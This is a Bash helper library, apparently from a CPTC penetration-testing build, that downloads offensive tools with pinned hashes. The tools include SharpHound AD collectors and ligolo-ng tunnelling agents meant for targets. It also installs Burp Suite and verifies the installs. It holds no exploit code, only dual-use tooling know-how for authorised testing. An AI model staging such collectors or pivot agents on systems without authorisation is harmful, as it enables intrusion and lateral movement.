# SharpHound 1.x emits LEGACY BloodHound format. SharpHound 2.x emits CE format.
# They are NOT interchangeable and mixing a legacy collection with a CE one fails
# at ingest. We run BOTH viewers on purpose (see ad.sh and windows.ps1), so both
# collectors are shipped, into separate directories, so nobody can grab the wrong
# one in a hurry:
#   ~/dropzone/windows/legacy/  -> SharpHound 1.1.1 -> BloodHound 4.3.1 on Windows
#   ~/dropzone/windows/ce/      -> SharpHound 2.x   -> BloodHound CE on Kali
# BloodHoundAD -> SpecterOps. As with linpeas the old URL still redirects (206
# today), so this is pre-emptive: GitHub org redirects stop working the moment
# anyone registers the abandoned name.
PIN_URL[sharphound_legacy]="https://github.com/SpecterOps/SharpHound/releases/download/v1.1.1/SharpHound-v1.1.1.zip"
PIN_VER[sharphound_legacy]="v1.1.1"; PIN_SHA[sharphound_legacy]="224d47658e0e7ddc256eb97725179a35e42fed02f7717cf5b62afbae26dcb36b"

PIN_URL[sharphound_ce]="https://github.com/SpecterOps/SharpHound/releases/download/v2.17.0/SharpHound_v2.17.0_windows_x86.zip"
PIN_VER[sharphound_ce]="v2.17.0";    PIN_SHA[sharphound_ce]="09ef123ada22be00a6af4dbfa28f9aa357930205f88991374373d634609efb03"

# --- ligolo-ng: the pivot tool the build did not have -----------------------
# chisel, sshuttle and proxychains were the whole pivoting story. ligolo-ng gives
# a real routed tunnel (TUN interface) rather than a SOCKS proxy everything has to
# be wrapped in, which matters most for exactly the AD tooling that behaves badly
# through proxychains. Proxy runs on Kali, agent goes on the target.
PIN_URL[ligolo_proxy]="https://github.com/nicocha30/ligolo-ng/releases/download/v0.9.2/ligolo-ng_proxy_0.9.2_linux_amd64.tar.gz"
PIN_VER[ligolo_proxy]="v0.9.2";      PIN_SHA[ligolo_proxy]="6c683c403502d366276595197749e620c975908dae7314c21079ec8ebee4e5d0"

PIN_URL[ligolo_agent_win]="https://github.com/nicocha30/ligolo-ng/releases/download/v0.9.2/ligolo-ng_agent_0.9.2_windows_amd64.zip"
PIN_VER[ligolo_agent_win]="v0.9.2";  PIN_SHA[ligolo_agent_win]="bf1e02df68f5bbae9fb8da65f423f0da1537381298730d943cc7dc2fa95cdd39"

PIN_URL[ligolo_agent_lin]="https://github.com/nicocha30/ligolo-ng/releases/download/v0.9.2/ligolo-ng_agent_0.9.2_linux_amd64.tar.gz"
PIN_VER[ligolo_agent_lin]="v0.9.2";  PIN_SHA[ligolo_agent_lin]="714534917a4a58812669619667cc57dfad03d34d0de5b0d7c468d76819f84111"

# Where each box records what it ACTUALLY got. Diff this file between two
# operators' boxes: any difference is a build that will not reproduce.
PINS_LOCK="${PINS_LOCK:-$USER_HOME/pins.lock}"

record_pin() {   # <name> <version-or-commit> <sha256-or--> [path]
    # The 5th column (path) is what makes 'pins.sh --audit' possible: it lets a
    # later run re-hash exactly what landed on THIS box without lib.sh having to
    # carry a destination map that would drift from the call sites. "-" means
    # there is no single file to re-check (a clone, or a compiled Go binary).
    printf '%s\t%s\t%s\t%s\t%s\n' \
        "$(date '+%Y-%m-%dT%H:%M:%S')" "$1" "$2" "$3" "${4:--}" >> "$PINS_LOCK"
}

# verify_on_disk <pin-name> <path>
# Compare a file ALREADY on disk against the manifest. Shared by fetch_pinned's
# skip path and by 'pins.sh --audit', so both answer the question the same way.
# Returns 0 if it matches (or is unpinned), 1 on a mismatch.
verify_on_disk() {
    local name=$1 f=$2 pre=${3:-} want=${PIN_SHA[$1]:-TBD} ver=${PIN_VER[$1]:-?} got
    # Hash with the SAME privilege the file was written with. See the long note
    # in fetch_pinned: a sudo-written file the calling user cannot read produced
    # an empty hash, which was then reported as a MISMATCH.
    got=$($pre sha256sum "$f" 2>/dev/null | cut -d' ' -f1)
    if [ -z "$got" ]; then
        print_warning "$name present but unreadable: $f"
        return 1
    fi
    if [ "$want" = "TBD" ]; then
        print_warning "$name already present, UNVERIFIED (no pinned hash; got ${got:0:16}...)"
        UNPINNED+=("$name")
        record_pin "$name" "$ver" "${got:--}" "$f"
        return 0
    fi
    if [ "$got" = "$want" ]; then
        print_success "$name already present and matches the pinned sha256"
        record_pin "$name" "$ver" "${got:--}" "$f"
        return 0
    fi
    print_error "$name ON DISK DOES NOT MATCH THE PIN"
    print_error "  expected ${want:0:16}...  got ${got:0:16}..."
    print_error "  $f"
    print_error "  This file predates the pin, was modified, or was swapped."
    print_error "  Delete it and re-run to fetch the pinned version."
    HASH_MISMATCH+=("$name")
    return 1
}

# fetch_pinned <pin-name> <dest> [sudo]
# Idempotent, retries, verifies sha256 when the manifest has one, records what
# actually landed, and flags anything unpinned.
#
# NOTE ON THE SKIP PATH. This used to `return 0` the moment the destination
# existed, BEFORE hashing it. That quietly hollowed out the whole pin mechanism:
#  * every box built before the hashes were recorded kept its unverified
#    artifacts forever, because re-running all.sh/ad.sh never re-checked them;
#  * a truncated, modified or swapped file that already existed was never caught;
#  * record_pin was skipped too, so ~/pins.lock came out INCOMPLETE - which
#    silently broke the "diff pins.lock between two operators' boxes" check that
#    REHEARSAL.md relies on as its reproducibility test.
# The skip path now verifies instead of assuming. It still never re-downloads.
fetch_pinned() {
    local name=$1 dest=$2 pre=${3:-} url=${PIN_URL[$1]:-} want=${PIN_SHA[$1]:-TBD} ver=${PIN_VER[$1]:-?} got
    if [ -z "$url" ]; then
        print_error "fetch_pinned: no manifest entry for '$name'"
        return 1
    fi
    if [ -s "$dest" ]; then
        verify_on_disk "$name" "$dest" "$pre"
        return $?
    fi
    # --retry-all-errors for the same reason as install_burp_latest: plain --retry
    # covers only what curl deems transient, so a mid-transfer connection reset
    # (curl 56) is not retried at all. These are small files, so the exposure is
    # smaller, but the fix is one flag and the manifest is 32 downloads wide.
    if ! $pre curl -fSL --retry 3 --retry-all-errors --connect-timeout 15 "$url" -o "$dest"; then
        print_warning "download failed: $(basename "$dest")"
        return 1
    fi
    # ------------------------------------------------------------------
    # DETERMINISTIC MODE. curl creates the file as 0666 & ~umask, so the
    # permissions of everything we install depended on the umask of whoever
    # launched the build. On the clean-VM run that umask was 0007, so artifacts
    # landed root-only 0640 and the whole chain below collapsed - see the note
    # on the hash. 0644 is the baseline; call sites that install an executable
    # chmod 0755 afterwards (explicit mode, NOT `chmod +x`, which itself
    # respects the umask and would reintroduce the same drift).
    $pre chmod 0644 "$dest" 2>/dev/null
    # ------------------------------------------------------------------
    # HASH WITH THE SAME PRIVILEGE WE DOWNLOADED WITH.
    # This line used to be a bare `sha256sum "$dest"`. When $pre is `sudo`, the
    # file belongs to root, and if the umask made it unreadable to us the hash
    # came back EMPTY - which does not equal the pin, so it was reported as:
    #     [-] kerbrute SHA256 MISMATCH - expected 710a9d2653c8bd36... got ...
    #     [-]   Do NOT use this file until you know why.
    # The file was byte-perfect. The real error was "Permission denied", and
    # the message said the artifact was tampered with - the most alarming thing
    # this script can say, about a file that was fine. It also returned 1, which
    # short-circuited the `&& sudo chmod +x` in the caller, so kerbrute and
    # windapsearch were left non-executable as well.
    got=$($pre sha256sum "$dest" 2>/dev/null | cut -d' ' -f1)
    if [ -z "$got" ]; then
        print_error "$name downloaded but CANNOT BE HASHED (unreadable even with '${pre:-no sudo}')"
        print_error "  $dest - this is a permissions problem, NOT a bad download."
        return 1
    fi
    if [ "$want" = "TBD" ]; then
        print_warning "$name fetched UNVERIFIED (version: $ver, sha256: ${got:0:16}...)"
        UNPINNED+=("$name")
    elif [ "$got" = "$want" ]; then
        print_success "$name verified against pinned sha256"
    else
        print_error "$name SHA256 MISMATCH - expected ${want:0:16}... got ${got:0:16}..."
        print_error "  Do NOT use this file until you know why. $dest"
        HASH_MISMATCH+=("$name")
        return 1
    fi
    record_pin "$name" "$ver" "${got:--}" "$dest"
    return 0
}

# clone_pinned <name> <url> <dest-dir> [tag]
# With a tag: shallow clone of exactly that tag. Without: clones HEAD and records
# the commit, so two boxes can at least be COMPARED even when not pinned.
clone_pinned() {
    local name=$1 url=$2 dir=$3 tag=${4:-} commit
    # A clone the background prefetch made (see prefetch_clone) is a FRESH clone,
    # not a re-run: it carries a marker, and gets exactly the reporting and
    # record_pin a clone made here would. Without this, a prefetched clone would
    # fall into the plain skip below and be missing from pins.lock.
    if [ -f "$dir/.git/cptc-prefetched" ]; then
        rm -f "$dir/.git/cptc-prefetched"
        if [ -n "$tag" ]; then
            print_success "$name cloned at $tag (background prefetch)"
        else
            print_warning "$name cloned at HEAD (UNPINNED, background prefetch)"
            UNPINNED+=("$name")
        fi
        commit=$(git -C "$dir" rev-parse HEAD 2>/dev/null || echo "-")
        record_pin "$name" "${tag:-HEAD}" "$commit" "$dir"
        return 0
    fi
    if [ -d "$dir" ]; then
        print_success "$name already present (skip)"
        return 0
    fi
    if [ -n "$tag" ]; then
        if ! git clone --depth 1 --branch "$tag" "$url" "$dir"; then
            print_warning "$name clone failed (tag $tag)"
            return 1
        fi
        print_success "$name cloned at $tag"
    else
        # --depth 1 even when untagged: none of these clones need history (they are
        # tool checkouts, not something we develop in), and a shallow clone of the
        # default branch is markedly faster and smaller. record_pin still captures
        # the exact HEAD sha below, so the pin is no weaker than a full clone was.
        if ! git clone --depth 1 "$url" "$dir"; then
            print_warning "$name clone failed"
            return 1
        fi
        print_warning "$name cloned at HEAD (UNPINNED)"
        UNPINNED+=("$name")
    fi
    commit=$(git -C "$dir" rev-parse HEAD 2>/dev/null || echo "-")
    record_pin "$name" "${tag:-HEAD}" "$commit" "$dir"
    return 0
}

# go_install <binary> <module> [version]
# 'go install' COMPILES from source, so skip when the binary exists. Version
# defaults to @latest, which is UNPINNED - the installed version is recorded so
# it can be pinned later.
go_install() {
    local bin=$1 mod=$2 ver=${3:-latest} out
    # Guard ONLY on our own GOPATH binary, not on `command -v`.
    # `command -v httpx` is satisfied by Kali's packaged httpx, so go install was
    # skipped and the distro build - often a major version behind - was what the
    # operator actually ran. The point of go_install is to get the current
    # upstream binary; the fact that an older one exists under /usr/bin is not a
    # reason to skip, it is the reason to bother.
    local marker="${GOPATH:-$HOME/go}/bin/.cptc-prefetched-$bin"
    if [ -x "${GOPATH:-$HOME/go}/bin/$bin" ] && [ ! -f "$marker" ]; then
        print_success "$bin already installed in GOPATH (skip)"
        return 0
    fi
    # Built by the background prefetch (prefetch_go): report and record it as a
    # fresh install, exactly as if `go install` had just run here.
    if [ -x "${GOPATH:-$HOME/go}/bin/$bin" ] || go install "${mod}@${ver}" 2>/dev/null; then
        rm -f "$marker"
        # go honours the ambient umask, so at umask 0007 these came out
        # -rwxrwx--- inside a drwxrwx--- directory. It works for the owner, but
        # the mode of the build should not depend on who launched it, and a
        # non-traversable ~/go/bin breaks anything run as another account.
        chmod 0755 "${GOPATH:-$HOME/go}/bin" "${GOPATH:-$HOME/go}/bin/$bin" 2>/dev/null
        print_success "$bin installed (@$ver)"
        [ "$ver" = "latest" ] && UNPINNED+=("$bin")
        out=$("$bin" -version 2>&1 | head -n1 || echo "-")
        record_pin "$bin" "@$ver" "$out" "-"
    else
        print_warning "$bin install failed"
    fi
    return 0
}

# ---------------------------------------------------------------------------
# BACKGROUND PREFETCH  - downloads overlap the apt phase instead of following it
# ---------------------------------------------------------------------------
# all.sh used to be strictly serial: ~25 pinned downloads, ~17 git clones and four
# `go install` builds all waited for the apt batch to finish, although none of
# them touches the dpkg lock. They now run in background jobs WHILE apt works.
#
# THE DESIGN RULE: a prefetch only ever puts a finished, verified artifact at the
# exact path the serial code will look at - it never records, reports or
# post-processes anything. The serial calls (fetch_pinned / clone_pinned /
# go_install) run UNCHANGED afterwards and take their "already there" path, so
# pins.lock, UNPINNED, HASH_MISMATCH and every message come out exactly as in a
# serial build. Consequences, all deliberate:
#   * A prefetch that fails, or is missing from a list, costs nothing but time:
#     the serial call downloads it as it always did, and reports any failure.
#   * Files land via temp file + hash check + rename, so the serial path can never
#     see a half-written file. A hash MISMATCH is discarded, not kept: the serial
#     download then reproduces it and reports it through the normal path.
#   * Clones land via temp dir + rename, with a marker clone_pinned consumes.
#   * Never `sudo`: anything destined for a root-owned path is left to the serial
#     path (kerbrute, windapsearch, kali-wordlists).
#   * The consumer MUST prefetch_wait its job first. Until then a clone dir may
#     not exist yet, and the serial path would simply download it again.
# Job output goes to a private log and is replayed into the build log at wait
# time, so all_install.log still holds everything, un-interleaved.
declare -A PREFETCH_PID=()
PREFETCH_LOGDIR=""

prefetch_file() {   # <pin-name> <dest>
    local name=$1 dest=$2 url=${PIN_URL[$1]:-} want=${PIN_SHA[$1]:-TBD} tmp got
    [ -n "$url" ] || { echo "[prefetch] $name: no manifest entry (serial path will report it)"; return 1; }
    [ -s "$dest" ] && return 0
    mkdir -p "$(dirname "$dest")" || return 1
    tmp="$dest.prefetch.$BASHPID"
    if ! curl -fsSL --retry 3 --retry-all-errors --connect-timeout 15 "$url" -o "$tmp"; then
        echo "[prefetch] $name: download failed - the serial step will retry it"
        rm -f "$tmp"; return 1
    fi
    got=$(sha256sum "$tmp" 2>/dev/null | cut -d' ' -f1)
    if [ "$want" != "TBD" ] && [ "$got" != "$want" ]; then
        echo "[prefetch] $name: sha256 mismatch - discarded; the serial step re-fetches and reports it"
        rm -f "$tmp"; return 1
    fi
    chmod 0644 "$tmp" && mv -f "$tmp" "$dest" && echo "[prefetch] $name: ok"
}

prefetch_clone() {  # <name> <url> <dir> [tag]   - same arguments as clone_pinned
    local name=$1 url=$2 dir=$3 tag=${4:-} tmp
    [ -e "$dir" ] && return 0
    mkdir -p "$(dirname "$dir")" || return 1
    tmp="$dir.prefetch.$BASHPID"
    rm -rf "$tmp"
    if git -c advice.detachedHead=false clone -q --depth 1 ${tag:+--branch "$tag"} "$url" "$tmp" \
       && touch "$tmp/.git/cptc-prefetched" && mv -T "$tmp" "$dir"; then
        echo "[prefetch] $name: cloned"
    else
        echo "[prefetch] $name: clone failed - the serial step will retry it"
        rm -rf "$tmp"; return 1
    fi
}

prefetch_go() {     # <binary> <module> [version]   - same arguments as go_install
    local bin=$1 mod=$2 ver=${3:-latest} gobin="${GOPATH:-$HOME/go}/bin"
    [ -x "$gobin/$bin" ] && return 0
    if go install "${mod}@${ver}" 2>&1 | tail -n 3; [ -x "$gobin/$bin" ]; then
        touch "$gobin/.cptc-prefetched-$bin"
        echo "[prefetch] $bin: built"
    else
        echo "[prefetch] $bin: build failed - the serial step will retry it"
        return 1
    fi
}

# prefetch_start <label> <function> - run <function> as a background job. Idempotent
# per label, so a section can start its job early AND again where it is consumed.
# A label runs at most ONCE per build: after prefetch_wait it is marked "done",
# and starting it again is a no-op rather than a second download.
prefetch_start() {
    local label=$1 fn=$2
    [ -n "${PREFETCH_PID[$label]:-}" ] && return 0
    [ -n "$PREFETCH_LOGDIR" ] || PREFETCH_LOGDIR=$(mktemp -d "${TMPDIR:-/tmp}/cptc-prefetch.XXXXXX") || return 1
    # GIT_TERMINAL_PROMPT=0 / stdin from /dev/null: a repo that has gone private
    # or been deleted makes GitHub ask for a username. In the foreground that is a
    # visible hang; in a background job it would be an invisible one.
    ( export GIT_TERMINAL_PROMPT=0 GIT_ASKPASS=/bin/true; "$fn" ) \
        </dev/null >"$PREFETCH_LOGDIR/$label.log" 2>&1 &
    PREFETCH_PID[$label]=$!
    print_status "Background prefetch '$label' started (downloads overlap the apt phase)"
}

# prefetch_wait <label> - block until the job is done, then replay its log here.
prefetch_wait() {
    local label=$1 pid=${PREFETCH_PID[$1]:-}
    [ -n "$pid" ] && [ "$pid" != done ] || return 0
    if kill -0 "$pid" 2>/dev/null; then
        print_status "Waiting for background prefetch '$label' to finish..."
    fi
    wait "$pid" 2>/dev/null
    # `wait` only works on children of THIS shell. Called from a subshell - e.g.
    # `prefetch_wait go | grep ...`, which is exactly how the first container test
    # got it wrong - it returns at once while the job is still running, and the
    # serial consumer then races the job. Poll until the process is really gone.
    while kill -0 "$pid" 2>/dev/null; do sleep 1; done
    PREFETCH_PID[$label]=done
    if [ -s "$PREFETCH_LOGDIR/$label.log" ]; then
        print_status "Background prefetch '$label' log:"
        sed 's/^/    /' "$PREFETCH_LOGDIR/$label.log"
    fi
    rm -f "$PREFETCH_LOGDIR/$label.log"
}

# Call before the script ends, so no job outlives the build or loses its log.
prefetch_wait_all() {
    local label
    for label in "${!PREFETCH_PID[@]}"; do prefetch_wait "$label"; done
    [ -n "$PREFETCH_LOGDIR" ] && rmdir "$PREFETCH_LOGDIR" 2>/dev/null
    return 0
}

# ---------------------------------------------------------------------------
# BURP SUITE COMMUNITY - latest, straight from PortSwigger
# ---------------------------------------------------------------------------
# WHY NOT THE APT PACKAGE. Kali's 'burpsuite' is whatever version the archive
# froze, and the rules only permit Community (Pro is banned), so we want to be
# explicit about which edition we installed as well as be current. This pulls the
# official "latest community" build, which is non-interactive and unambiguous.
#
# WHY THE JAR AND NOT THE .sh INSTALLER. The Linux installer is an install4j
# bundle that wants a GUI unless it is driven with unattended flags, and those
# flags differ between install4j versions. The jar has no installer at all - one
# download, one wrapper script, nothing to answer.
#
# ⚠️ JAVA 21 IS REQUIRED, AND openjdk-11 IS NOT ENOUGH. Measured against the
# 2026.3.3 jar: burp/StartBurp itself is class-file major 65 and 21,371 of the
# baseline classes are major 65, i.e. Java 21. (The jar is Multi-Release, so its
# major-69/Java-25 entries live under META-INF/versions and are overlays, not the
# floor.) An older JVM dies with UnsupportedClassVersionError. all.sh therefore
# installs default-jdk alongside openjdk-11-jdk - 11 stays because ysoserial's
# gadget chains want an old runtime - and the wrapper below picks a JVM >= 21
# rather than trusting whatever 'java' happens to point at.
#
# NOT IN THE PIN MANIFEST, on purpose: the whole point is "latest", and an
# enforced sha256 against a moving URL would fail the build every time
# PortSwigger ships a release. The version and sha256 of what landed are still
# written to pins.lock, so a box-to-box diff still catches a divergence.
BURP_URL="https://portswigger.net/burp/releases/download?product=community&type=Jar"
BURP_DIR="/opt/burpsuite"

# Read the version out of the download's Content-Disposition with a 1-byte range
# request, so we can tell "already current" from "needs updating" for the price of
# 201 bytes instead of 653 MB. A plain HEAD does not return the header.
burp_latest_version() {
    curl -fsSL --max-time 60 -r 0-0 -D - -o /dev/null "$BURP_URL" 2>/dev/null \
        | tr -d '\r' \
        | sed -n 's/.*filename=burpsuite_community_v\([0-9][^;[:space:]]*\)\.jar.*/\1/p' \
        | head -n1
}

install_burp_latest() {
    local want installed jar sha
    want=$(burp_latest_version)
    if [ -z "$want" ]; then
        print_warning "Could not determine the latest Burp version (no egress?)"
        if [ -s "$BURP_DIR/burpsuite.jar" ]; then
            print_warning "  Keeping the Burp already installed at $BURP_DIR"
            return 0
        fi
        return 1
    fi
    installed=$(cat "$BURP_DIR/VERSION" 2>/dev/null || echo "")
    if [ "$installed" = "$want" ] && [ -s "$BURP_DIR/burpsuite.jar" ]; then
        print_success "Burp Suite Community $want already installed (latest)"
        return 0
    fi
    [ -n "$installed" ] && print_status "Burp $installed installed, $want is current - updating"

    jar="$BURP_DIR/burpsuite_community_v${want}.jar"
    sudo mkdir -p "$BURP_DIR" || return 1
    print_status "Downloading Burp Suite Community $want (~650 MB, the single"
    print_status "  largest download in the build after the desktop)..."
    # 653 MB over somebody else's network, so this curl is built to survive a bad
    # few minutes. A teammate's run died at 412 MB of 653 MB with
    #     curl: (56) Recv failure: Connection reset by peer
    # after throughput had sagged to 186 KB/s, and the old code then deleted the
    # .part file - binning 412 MB and leaving the box with no Burp.
    #
    #  -C -                 RESUME from whatever is already in .part. Verified
    #                       both ways: with no file present curl starts at 0 and
    #                       completes, and on a deliberately truncated file it
    #                       resumes and the sha256 of the result still MATCHES,
    #                       so a resumed jar is byte-correct and not Frankenstein.
    #  --retry-all-errors   `--retry 3` ALONE DID NOT HELP, and that is the whole
    #                       point: curl only retries what it considers transient
    #                       (timeouts, 5xx, 429). A mid-transfer connection reset
    #                       - error 56, exactly what happened - is not in that
    #                       set, so the three retries never fired once.
    #  --speed-limit/-time  abort if throughput stays under 100 KB/s for 60 s, so
    #                       a dying connection fails fast and gets retried from
    #                       where it stopped, instead of crawling. At the 186 KB/s
    #                       that run was seeing, 653 MB would take over an hour.
    if ! sudo curl -fSL -C - --retry 5 --retry-all-errors --retry-delay 5 \
                   --connect-timeout 15 --speed-limit 102400 --speed-time 60 \
                   "$BURP_URL" -o "$jar.part"; then
        print_warning "Burp download failed after $(sudo stat -Lc %s "$jar.part" 2>/dev/null || echo 0) of ~685000000 bytes"
        print_warning "  The partial file is KEPT - re-running all.sh RESUMES it, it does not restart."
        # .part is KEPT on a download failure, deliberately - that is what
        # makes `-C -` above worth having. Re-running all.sh resumes from here
        # rather than starting the 653 MB again. It is only deleted below, when
        # the bytes have been proven wrong.
        sudo chmod 0644 "$jar.part" 2>/dev/null
        return 1
    fi
    # A captive portal answers 200 with an HTML page. A jar starts "PK", and a
    # Burp jar in particular contains its own entry point - check both, because a
    # truncated download is still a valid-looking zip header.
    if ! sudo head -c 2 "$jar.part" | grep -qa "^PK"; then
        print_error "Burp download is not a zip/jar - captive portal or error page?"
        sudo rm -f "$jar.part"
        return 1
    fi
    if ! sudo unzip -l "$jar.part" 'burp/StartBurp.class' >/dev/null 2>&1; then
        print_error "Burp jar has no burp/StartBurp.class - truncated download"
        sudo rm -f "$jar.part"
        return 1
    fi
    sudo mv -f "$jar.part" "$jar"
    # Explicit modes for the same reason as fetch_pinned: `sudo mkdir` and
    # `sudo curl` both honour the ambient umask, and at umask 0007 this directory
    # came out drwxr-x--- root:root. The 685 MB jar was downloaded perfectly and
    # the operator could not traverse the directory to reach it, so the
    # verification pass reported "Burp jar NOT found" on a complete download.
    sudo chmod 0755 "$BURP_DIR"
    sudo chmod 0644 "$jar"
    # The STABLE name everything else refers to. Do not remove this again:
    # install_burp_latest's own "already at the wanted version" check, the
    # /usr/local/bin/burpsuite launcher's JAR= path, and all.sh's Burp
    # verification all point at $BURP_DIR/burpsuite.jar, never at the versioned
    # filename - that is the whole point of the symlink, since the version
    # changes on every PortSwigger release.
    sudo ln -sfn "$jar" "$BURP_DIR/burpsuite.jar"
    printf '%s\n' "$want" | sudo tee "$BURP_DIR/VERSION" >/dev/null
    sudo chmod 0644 "$BURP_DIR/VERSION"
    sha=$(sha256sum "$jar" 2>/dev/null | cut -d' ' -f1)
    record_pin "burpsuite" "$want" "${sha:--}" "$jar"
    print_success "Burp Suite Community $want -> $jar"

    # Launcher. Written as a here-doc through tee because /usr/local/bin needs root.
    sudo tee /usr/local/bin/burpsuite >/dev/null <<'WRAPPER'
#!/bin/sh
# Burp Suite Community launcher - installed by the CPTC build scripts.
# Picks a JVM of at least 21, because Burp's own entry point is compiled for 21
# and Kali also ships openjdk-11 (kept for ysoserial). Trusting bare `java` here
# would hand Burp whatever happens to be first on PATH and fail with
# UnsupportedClassVersionError, which reads like a corrupt download rather than a
# wrong JVM and costs an hour to diagnose.
JAR=/opt/burpsuite/burpsuite.jar
pick_java() {
    for cand in $(ls -d /usr/lib/jvm/*/bin/java 2>/dev/null | sort -rV) \
                /usr/lib/jvm/default-java/bin/java "$(command -v java 2>/dev/null)"; do
        [ -x "$cand" ] || continue
        v=$("$cand" -version 2>&1 | sed -n 's/.*version "\([0-9][0-9]*\).*/\1/p' | head -n1)
        [ -n "$v" ] && [ "$v" -ge 21 ] 2>/dev/null && { printf '%s' "$cand"; return 0; }
    done
    return 1
}
JAVA=$(pick_java) || {
    echo "burpsuite: no Java 21+ found. Install one:  sudo apt install -y default-jdk" >&2
    exit 1
}
exec "$JAVA" -jar "$JAR" "$@"
WRAPPER
    sudo chmod 0755 /usr/local/bin/burpsuite
    print_success "Launcher: /usr/local/bin/burpsuite"

    # Desktop entry, so Burp is launchable from the XFCE session start.sh sets up
    # over xRDP - which is the whole reason that desktop is installed.
    # Mode set explicitly below for the same umask reason as the jar: at umask 0007
    # `sudo tee` created this 0640 root:root, so the operator's own desktop could
    # not read our menu entry - leaving only Kali's packaged Burp in the menu,
    # which has no logging extension. That is the exact failure this entry exists
    # to prevent.
    sudo tee /usr/share/applications/burpsuite.desktop >/dev/null <<'DESKTOP'
[Desktop Entry]
Type=Application
Name=Burp Suite Community
Comment=Web security testing (Community edition)
Exec=/usr/local/bin/burpsuite
Terminal=false
Categories=Development;Security;
DESKTOP
    sudo chmod 0644 /usr/share/applications/burpsuite.desktop
    fin_msg "Burp Suite Community $want"
    return 0
}

# ---------------------------------------------------------------------------
# VERIFICATION HELPERS
# ---------------------------------------------------------------------------
# These used to exist TWICE - once in all.sh and once in ad.sh, as near-identical
# ~80-line blocks with different counter names (PASS/FAIL vs AD_PASS/AD_FAIL). The
# duplication is gone because the two scripts are now one, and the helpers live
# here because this is where shared code belongs.
#
# THE CONTRACT: RUN the tool, do not just locate it. 'command -v' passes for a
# file that cannot execute - wrong arch, missing shared library, half-configured
# package, truncated download - which is exactly the failure a rebuilt box hits.
#
# COUNTERS use VAR=$((VAR+1)), never ((VAR++)). Post-increment returns the OLD
# value, so at 0 the arithmetic result is 0 and bash reads that as exit status 1;
# any 'cmd && ok && ((PASS++)) || fail' chain then runs BOTH branches. That bug
# was live once and printed "X verified" and "X NOT working" for the same tool.
PASS=0
WARN=0
# Which checks only WARNED, so they can be listed at the end. A pattern mismatch
# is deliberately a warning rather than a failure (the tool does exist and did
# run), but that meant two DRIFTED regexes - gobuster's `version` subcommand and
# evil-winrm's tty-only banner - sat in the "Warnings: 2" line for an unknown
# number of runs with nobody looking at which two. A count is not a diagnosis.
WARN_DETAIL=()
FAIL=0

# _run_check <desc> <command> [pattern]
#   no pattern -> the command must exit 0.
#   pattern    -> exit status is IGNORED and the OUTPUT must match /pattern/i.
#                 Needed because many tools print their banner then exit non-zero
#                 (hydra -h, proxychains4 -h, responder -h).
# Wrapped in 'timeout' so one hanging tool cannot stall the whole run.
_run_check() {
    local desc=$1 cmd=$2 pat=${3:-} out rc
    out=$(timeout 180 bash -c "$cmd" 2>&1); rc=$?
    if [ "$rc" -eq 124 ]; then
        print_warning "$desc TIMED OUT during verification"
        WARN=$((WARN+1)); WARN_DETAIL+=("$desc: timed out"); return 0
    fi
    if [ -n "$pat" ]; then
        if printf '%s' "$out" | grep -qaiE "$pat"; then
            print_success "$desc verified"; PASS=$((PASS+1))
        else
            print_warning "$desc ran but its output did not match /$pat/ - suspect"
            WARN=$((WARN+1)); WARN_DETAIL+=("$desc: output did not match /$pat/")
        fi
        return 0
    fi
    if [ "$rc" -eq 0 ]; then
        print_success "$desc verified"; PASS=$((PASS+1))
    else
        print_warning "$desc is installed but FAILED to run (exit $rc)"
        WARN=$((WARN+1)); WARN_DETAIL+=("$desc: installed but exited $rc")
    fi
    return 0
}

# check_tool <name> [command] [pattern] - PATH lookup first, then run it.
check_tool() {
    local tool=$1
    if ! command -v "$tool" &>/dev/null; then
        print_error "$tool NOT installed"
        FAIL=$((FAIL+1)); return 0
    fi
    _run_check "$tool" "${2:-$tool --version}" "${3:-}"
}

# check_cmd <desc> <command> [pattern] - for things not on PATH (repo checkouts
# invoked through their interpreter).
check_cmd() { _run_check "$1" "$2" "${3:-}"; }

# check_file - existence only. Correct for DIRECTORIES; do not use it for files
# we downloaded (see check_payload).
check_file() {
    local file=$1 desc=$2
    if [ -e "$file" ]; then
        print_success "$desc verified"; PASS=$((PASS+1))
    else
        print_error "$desc NOT found"; FAIL=$((FAIL+1))
    fi
}

# check_payload <path> <desc> <pattern> [min-bytes] [pin-name] - for DOWNLOADED files.
# 'curl -f' catches a 404, but a proxy or captive-portal interception page answers
# 200 and lands on disk as a perfectly successful download. So: check the size,
# then sniff the first 2 KB for what the file should actually contain. This is the
# check that catches "linpeas.sh is 1.4 KB of HTML".
#
# TWO BUGS FOUND BY THE FIRST REAL all.sh RUN, both of which made this function
# report a FAIL on a file that was perfectly fine. A verification pass that cries
# wolf on the single biggest download in the build teaches people to ignore it,
# so these matter more than the count of 4 failures suggests.
#
# 1. `stat -c %s` DOES NOT FOLLOW SYMLINKS. GNU stat uses lstat() by default, so
#    on a symlink it returns the length of the TARGET PATH STRING, not the file.
#    /opt/burpsuite/burpsuite.jar is a symlink that install_burp_latest points at
#    the versioned jar, and the run reported:
#        "Burp jar is only 48 bytes (expected >= 100000000)"
#    48 is exactly strlen("/opt/burpsuite/burpsuite_community_v2026.3.3.jar").
#    Burp was installed, 650 MB of it, and the very next check confirmed it RUNS.
#    `stat -Lc` dereferences, which is what was meant all along.
#
# 2. A sha256 PIN IS STRONGER PROOF THAN ANY CONTENT SNIFF, so when we have one,
#    use it and skip the sniff. The sniff exists to catch an HTTP 200 that is
#    really an error page - something that cannot possibly match a pinned hash.
#    PrivescCheck.ps1 failed /function|param/ because itm4n's RELEASE build is a
#    single packed base64 blob (`$Verbalizes = "S1mDh0YWn46..."`), so the first
#    2 KB contain neither word. Its sha256 matched the pin exactly, both at
#    download time and when re-checked by hand. Guessing at the first 2 KB of
#    somebody else's release artifact is inherently brittle; a hash is not.
check_payload() {
    local f=$1 desc=$2 pat=$3 minb=${4:-1024} pin=${5:-} sz got want
    if [ ! -f "$f" ]; then
        print_error "$desc NOT found"; FAIL=$((FAIL+1)); return 0
    fi
    sz=$(stat -Lc %s "$f" 2>/dev/null || echo 0)
    if [ "$sz" -lt "$minb" ]; then
        print_error "$desc is only ${sz} bytes (expected >= ${minb}) - truncated or an error page"
        FAIL=$((FAIL+1)); return 0
    fi
    if [ -n "$pin" ]; then
        want=${PIN_SHA[$pin]:-TBD}
        if [ "$want" != "TBD" ]; then
            got=$(sha256sum "$f" 2>/dev/null | cut -d' ' -f1)
            if [ "$got" = "$want" ]; then
                print_success "$desc verified by pinned sha256 (${sz} bytes)"
                PASS=$((PASS+1)); return 0
            fi
            print_error "$desc does NOT match its pinned sha256"
            print_error "  expected ${want:0:16}...  got ${got:0:16}...  ($f)"
            FAIL=$((FAIL+1)); return 0
        fi
    fi
